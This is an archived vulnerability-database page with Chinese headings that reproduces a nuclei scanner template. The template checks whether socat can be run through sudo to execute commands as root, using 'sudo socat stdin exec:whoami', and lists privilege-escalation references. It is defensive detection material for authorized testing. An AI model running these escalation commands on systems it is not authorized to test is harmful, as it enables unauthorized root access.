---
title: 'privesc-socat: Socat - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Socat
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-socat.yaml
biupoc_url: https://poc.biu.life/ti/GVbfwc5abRsbUTISOYhsjy1x8TFgTKO7KsFgS7KIkSKoz84M0-b1tOWE20lAiz2Xiw-l3pL3_JO48ho1kz2o
references:
- https://www.hackingarticles.in/linux-for-pentester-socat-privilege-escalation/
- https://gtfobins.org/gtfobins/socat/
- https://medium.com/@brsdncr/case-search-engine-rce-socat-7cdc5d7ab37a
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://github.com/frizb/Linux-Privilege-Escalation
---

# privesc-socat: Socat - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GVbfwc5abRsbUTISOYhsjy1x8TFgTKO7KsFgS7KIkSKoz84M0-b1tOWE20lAiz2Xiw-l3pL3_JO48ho1kz2o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Socat
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Socat is a command-line utility that establishes two bidirectional byte streams and transfers data between them. It can be used for a wide range of networking tasks, such as file transfer, port forwarding, and network testing. Socat is known for its versatility and is often used for creating complex network connections and proxies.

## PoC

```yaml
id: privesc-socat

info:
  name: Socat - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Socat is a command-line utility that establishes two bidirectional byte streams and transfers data between them. It can be used for a wide range of networking tasks, such as file transfer, port forwarding, and network testing. Socat is known for its versatility and is often used for creating complex network connections and proxies.
  reference:
    - https://gtfobins.github.io/gtfobins/socat/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,socat,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      socat stdin exec:whoami

  - engine:
      - sh
      - bash
    source: |
      sudo socat stdin exec:whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a004630440220203d5940862b69aa1be76a0829816a58f6f8ddab05dedfbc1eae523fdd8c4ba50220718465ace2e4b042f8f5e6f4ba540cedbe6916c678f20c36dd82cae07ef3d1bb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-socat-socat-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-socat-socat-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-socat.yaml
- https://www.hackingarticles.in/linux-for-pentester-socat-privilege-escalation/
- https://gtfobins.org/gtfobins/socat/
- https://medium.com/@brsdncr/case-search-engine-rce-socat-7cdc5d7ab37a
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://github.com/frizb/Linux-Privilege-Escalation
